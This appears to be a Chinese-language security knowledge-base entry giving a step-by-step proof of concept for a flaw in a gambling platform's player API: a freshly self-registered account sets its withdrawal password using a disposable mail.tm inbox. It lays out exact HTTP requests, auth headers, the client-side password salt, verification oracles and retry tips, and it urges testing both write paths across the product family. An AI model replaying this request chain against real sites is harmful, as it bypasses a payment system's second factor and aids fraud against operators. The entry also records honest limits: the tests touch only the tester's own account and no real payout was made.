# saas-pro 系博彩 H5 玩家端 `save/withdrawPwd`：提款密码可由零门槛玩家自助首设

## 一句话结论
`POST /api/saas-player/h5/player/save/withdrawPwd` 是**独立于** `POST /api/saas-player/h5/player/get/check/savewithdrawal/info`（见 kb#763）的第二条提款密码写面。只用「玩家自己填的任意第三方临时邮箱收到的真码」就能把提款密码设进去，全程无 KYC / 无实名 / 无绑手机 / 无绑卡 / 无图形码。设密成功后：

- `POST /api/saas-player/h5/player/get/personalInfo` 的 `withdrawSetStatus` 由 `0` 翻 `1`（`email` 顺带由 `''` 变成所填邮箱）；
- `POST /api/saas-player/player/upgrade/trade-pwd/check` 的 `passwordVer` 由 `false` 翻 `true`；
- 余额/资产逐字节零变化（零账变）。

> **与 kb#763 的关系**：两者是**不同 handler、不同 URL**（本条是 `org.springsaas.player.controller.PlayerH5Controller.saveWithdrawPwd(java.util.Map)`；kb#763 是 `get/check/savewithdrawal/info`）。实测两条都能独立设密，修其中一条不会关闭另一条 —— 打这个产品族时**两条都要过一遍**。

## 前置条件
1. **一枚零门槛自助注册的玩家账号**（无邀请码 / 无审核 / 无实名 / 无手机 / 无邮箱）：
   ```http
   POST /api/saas-pro-client-account-openapi/cash/h5/reg/player
   Authorization: Basic <base64("h5:" + H5 客户端 secret)>      # secret 从主站 H5 混淆 JS 取，不要写死
   Identity-Type: player
   Origin-Domain: <TARGET_HOST>
   Content-Type: application/json;charset=UTF-8

   {"regType":"1","username":"<随机用户名>","password":"<自设口令>","advicePage":"0"}
   ```
   → `200 len≈189 {"code":200,"success":true,"msg":"操作成功"}`
2. **换玩家 JWT**：
   ```http
   POST /api/saas-auth/oauth/token
   Content-Type: application/x-www-form-urlencoded

   grant_type=password&username=<u>&password=<p>&scope=all&deviceKey=<任意 md5>
   ```
   → 200，`Saas-Auth` 值形如 `bearer eyJ...`（**必须小写 `bearer ` 前缀**）。
3. **一个自控的第三方临时邮箱**：mail.tm 免费建箱即可，
   `POST https://api.mail.tm/accounts {"address":"<random>@<可用域>","password":"..."}` → 201；
   `POST https://api.mail.tm/token` 取 `mtok`；`GET https://api.mail.tm/messages` 收码。
4. **账号基线是「首设态」**：`personalInfo` 中 `email=''`、`mobile=''`、`realName=''`、`withdrawSetStatus=0`、`withdrawalPwd=''`。
5. 该站边缘可能强制 TLS1.2（TLS1.3 间歇 `UNEXPECTED_EOF_WHILE_READING`）：curl 用 `--tlsv1.2 --tls-max 1.2`，requests 用 `ssl_maximum_version=TLSv1.2` + 重试；建议单连接串行、pacing 3~6s。
6. 所有 `saas-player` 请求必带：`Saas-Auth: bearer <JWT>`、`Origin-Domain: <TARGET_HOST>`、`Identity-Type: player`、`Content-Type: application/json;charset=UTF-8`。

## 复现步骤

### 0) 基线（必做，否则分不清「首设」和「重置」）
```http
POST /api/saas-player/h5/player/get/personalInfo   {}
→ 200 len≈114 字段，关键值：email="" mobile="" realName="" withdrawSetStatus=0 withdrawalPwd="" balance=0 version=1

POST /api/saas-player/player/upgrade/trade-pwd/check   {"password":"000000"}
→ {"code":200,"success":true,"data":{"toUpgrade":true,"passwordVer":false}}

POST /api/saas-player/h5/wallet/assets   {}
→ sumAssets=0 / balance=0 / sumLineBalance=0
```

### 1) 确认 handler 真实挂载（不带 body 打一发，读 handler 签名）
```http
POST /api/saas-player/h5/player/save/withdrawPwd
（带 token，无 body）
→ 200 len≈202
{"code":400,"success":false,"data":{},"msg":"Required request body is missing: public org.springsaas.core.tool.api.R org.springsaas.player.controller.PlayerH5Controller.saveWithdrawPwd(java.util.Map)"}
```
这条回显同时告诉你入参是**裸 `java.util.Map`**（后续可顺手做一次 mass assignment 判读，见文末）。

### 2) 把验证码发到玩家自填的临时邮箱（账号当时 `email=''`）
```http
POST /api/saas-player/h5/player/get/send-email-code
Saas-Auth: bearer <JWT>
Content-Type: application/json;charset=UTF-8

{"email":"<mail.tm 新箱>","sceneId":"12","opFlag":"12","emailChecked":false,"advicePage":"0"}
```
→ `200 len≈50 {"code":200,"success":true,"data":2,"msg":"操作成功"}`

- **`data=2` 才代表真实投递**（`data=1` 是同箱配额去重）。
- 到 `GET https://api.mail.tm/messages` 收信：本条 sceneId=**12** 的邮件主题逐字为「**设置提款密码**」，正文 6 位码，5 分钟有效。
- 场景码可区分（同族实测）：`12`=设置提款密码、`13`=修改提款密码、`29`=验证码通知（kb#763 用 29）。**每条码一码一用，失败必须重新发。**

### 3) 首设提款密码（核心 PoC）
摘要算法（前端 `Ze()`，`_29FL2GP.js`）：`md5("W$!" + 明文 + "*&g@5")`，32 位小写十六进制；前端 `maxlength=6`，用 6 位纯数字最稳。
```http
POST /api/saas-player/h5/player/save/withdrawPwd
Saas-Auth: bearer <JWT>
Content-Type: application/json;charset=UTF-8

{"newWithdrawPwd":"<md5('W$!'+明文+'*&g@5')>",
 "confirmedPwd":"<同一摘要>",
 "opFlag":"1",
 "type":2,
 "mobile":"","mobileAreaCode":"86","countryCode":"CN","mobileVerifyCode":"",
 "email":"<上一步同一个 mail.tm 箱>",
 "emailVerifyCode":"<收到的 6 位码>"}
```
→ `HTTP 200 len=56 {"code":200,"success":true,"data":{},"msg":"提款密码修改成功！"}`

### 4) 决定性复核（两处状态位必须同时翻转）
```http
POST /api/saas-player/h5/player/get/personalInfo   {}
→ withdrawSetStatus 0→1；email ''→'<该箱>'（打码显示）；其余 110 字段不变

POST /api/saas-player/player/upgrade/trade-pwd/check   {"password":"000000"}
→ {"toUpgrade":false,"passwordVer":true}          # false → true

POST /api/saas-player/h5/wallet/assets   {}
→ 28 条 assetss 全 0，sumAssets/balance/sumLineBalance 逐字节零变化（证明只设密、不动钱）
```

### 5) 独立真值 oracle（排除「回显假阳性」）
同栈里 `drawing` 只判密码非空，`virdrawing` 才是**真比对密码库**：
```http
POST /api/saas-player/h5/wallet/virdrawing
Saas-Auth: bearer <JWT>

{"amount":1,"password":"<md5('W$!'+新明文+'*&g@5')>","withdrawalTypeId":22,
 "vircurrency":"NEWDDB","protocol":"NEWDDB",
 "virAddress":"<任意合法格式地址>","type":1}
```
- 用 **newWithdrawPwd 的摘要** → `200 len≈86 {"code":200,"success":true,"data":{"smsSendFlag":1,"checkBindMobile":1},"msg":"操作成功"}`（过了密码门，撞到下一道短信/绑手机门）
- 用**同请求里顺手注入的其它密钥**（如 `withdrawPwd` 字段里的另一串摘要）→ `{"code":20327,"msg":"提款密码有误！"}`

⇒ 服务端只采纳 `newWithdrawPwd`，密码真实写库，不是 200 回显的假象。

## 判据汇总
| 观察点 | 成立 | 不成立 |
|---|---|---|
| `save/withdrawPwd` 的 msg | `提款密码修改成功！` | `验证码无效或者不正确！` / 20327 |
| `trade-pwd/check` | `passwordVer: true` | 仍 `false` |
| `personalInfo.withdrawSetStatus` | `1` | 仍 `0` |
| `virdrawing` 用新摘要 | `code:200` + `smsSendFlag`/`checkBindMobile` | `code:20327 提款密码有误！` |

四个点必须同时成立才算打通；只看 HTTP 200 会误判。

## 顺手做的 mass assignment 判读（结论阴性，别当漏洞报）
同一发 `save/withdrawPwd` 里额外注入 `withdrawSetStatus:1` / `withdrawPwd` / `bankSetStatus:1` / `boundBankCard:true` / `balance:999` 五键，写后回读：`bankSetStatus` 仍 0、`boundBankCard` 仍 false、`balance` 仍 0，注入位摘要被 20327 拒绝 ⇒ 这个裸 `java.util.Map` handler **按白名单只消费 10 个真实字段，无 mass assignment 面**。`withdrawSetStatus 0→1` 是正规写入的必然副作用，不是注入证据。

## 失败时的常见原因
- **`code:400 验证码无效或者不正确！`**：① 码已被消费（一码一用）；② 超过 5 分钟；③ `sceneId`/`opFlag` 用错（本条设密是 `12`，不是 kb#763 的 `29`）；④ 码来自另一个箱而账号已绑定了别的邮箱（先用全新未绑号）。
- **发码返回 `data=1`**：同箱配额去重（第 3 次起），换新箱或等冷却；只有 `data=2` 是真投递。
- **59B「非法请求」**：漏 `Origin-Domain` 头。
- **401 / 非预期**：`Saas-Auth` 写成 `Bearer`（大写）或漏 `bearer ` 前缀。
- **TLS `UNEXPECTED_EOF_WHILE_READING`**：TLS1.3 被边缘掐断，强制 TLS1.2 并重试。
- **设密回 200 但 `passwordVer` 仍 false**：看 msg 是否真是「提款密码修改成功！」，别只看状态码。
- **mail.tm 收不到信**：换可用域重试，并核对 `data` 是否为 2。

## 影响与边界（如实）
- 提款密码是本系统资金操作的**唯一第二因子**（前端 `withdrawSetStatus=0` 时强制弹设置框，错误码 `20327` 专用于此）。本写面使任意免费注册、无手机、无邮箱、无实名的账号可完全自助把 `passwordVer` false→true，密码前置门对全体验证者账号永久失守。
- **未完成真实出款**：`virdrawing` 过密码门后回 `smsSendFlag=1 / checkBindMobile=1`，剩余卡点是收款账户与余额/短信绑手机层。故定 high 而非 critical。
- 未测跨用户（本链只作用于自有账号）。

## 证伪条件
- `send-email-code` 对未绑定邮箱账号自填的箱返回「未绑定邮箱」类拒绝，或 60s 内收不到码 → 不成立；
- 持真码提交 `save/withdrawPwd` 回「验证码无效或者不正确！」→ 不成立；
- `passwordVer` 仍 false / `withdrawSetStatus` 仍 0 / `virdrawing` 用新摘要仍回 20327 → 不成立。
实测三项均未命中。